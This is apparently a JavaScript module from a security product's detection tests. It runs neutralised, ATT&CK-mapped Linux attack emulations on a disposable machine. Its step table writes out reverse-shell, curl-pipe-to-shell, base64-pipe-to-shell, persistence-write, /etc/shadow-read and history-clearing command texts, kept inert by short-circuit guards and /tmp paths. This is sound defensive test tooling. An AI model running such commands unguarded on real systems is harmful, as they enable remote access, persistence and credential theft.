// SecurityIQ attack simulation, Linux subset (docs/agent/DETECTION-CONTENT.md 7).
//
// Safe, scripted, ATT&CK-mapped emulations for a DISPOSABLE test machine.
// Every step is hard-coded here (scenarios.json only names the step); none
// does harm: attack text sits behind `true ||` or `false &&` so it never
// runs, writes go under /tmp/siq-sim, and /etc/shadow is read for zero
// bytes. Each command keeps its shell alive for 3 s (`sleep 3; :`) so the
// agent reads the full command line. Never shipped in the agent.
//
// Used by deploy/local-pilot/ci/scope-detcontent.mjs, which runs the steps
// inside the agent's network namespace and lets the SERVER decide what was
// detected.
import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

export const SCENARIOS_PATH = join(dirname(fileURLToPath(import.meta.url)), '..', 'scenarios.json');

/** step id -> argv. The check (tools/attack-sim/check.mjs) proves these equal scenarios.json. */
export const LINUX_STEPS = {
  revshell_text: ['sh', '-c', 'true || bash -i >& /dev/tcp/127.0.0.1/9 0>&1; sleep 3; :'],
  curl_pipe_text: ['sh', '-c', 'false && curl -s http://127.0.0.1:9/x | sh; sleep 3; :'],
  base64_pipe: ['sh', '-c', 'echo ZWNobyBzaXEtc2ltCg== | base64 -d | sh; sleep 3; :'],
  cron_write: ['sh', '-c', 'echo "# siq-sim" > /tmp/siq-sim/etc/cron.d/siq; sleep 3; :'],
  authkeys_write: ['sh', '-c', 'echo "# siq-sim" >> /tmp/siq-sim/root/.ssh/authorized_keys; sleep 3; :'],
  sudoers_write: ['sh', '-c', 'echo "# siq-sim" > /tmp/siq-sim/etc/sudoers.d/siq; sleep 3; :'],
  shadow_read: ['sh', '-c', 'head -c 0 /etc/shadow; sleep 3; :'],
  history_clear: ['bash', '-c', 'history -c; unset HISTFILE; sleep 3; :'],
};

export function linuxScenarios() {
  return JSON.parse(readFileSync(SCENARIOS_PATH, 'utf8')).linux;
}

/**
 * Run every Linux scenario once. `exec(cmd, args)` runs a program on the
 * disposable machine (in CI: inside the agent's network namespace, as root)
 * and returns { ok }. Returns one record per scenario with the time it ran.
 */
export async function runLinuxScenarios({ exec, log = () => {}, sleep = (ms) => new Promise((r) => setTimeout(r, ms)), gapMs = 2000 }) {
  if (process.env.SIQ_DISPOSABLE_MACHINE !== '1') throw new Error('attack simulation runs only on disposable machines: set SIQ_DISPOSABLE_MACHINE=1');
  exec('mkdir', ['-p', '/tmp/siq-sim/etc/cron.d', '/tmp/siq-sim/etc/sudoers.d', '/tmp/siq-sim/root/.ssh']);
  const ran = [];
  try {
    for (const s of linuxScenarios()) {
      const argv = LINUX_STEPS[s.step];
      if (!argv) throw new Error(`no hard-coded step ${s.step}`);
      const at = new Date();
      const r = exec(argv[0], argv.slice(1));
      log(`attack-sim ${s.id} (${s.technique}): ${r.ok ? 'ran' : `exit ${r.status}`}`);
      ran.push({ id: s.id, name: s.name, technique: s.technique, expected_rules: s.expected_rules, required: s.required, ran_at: at.toISOString(), ok: r.ok });
      await sleep(gapMs);
    }
  } finally {
    exec('rm', ['-rf', '/tmp/siq-sim']);
  }
  return ran;
}
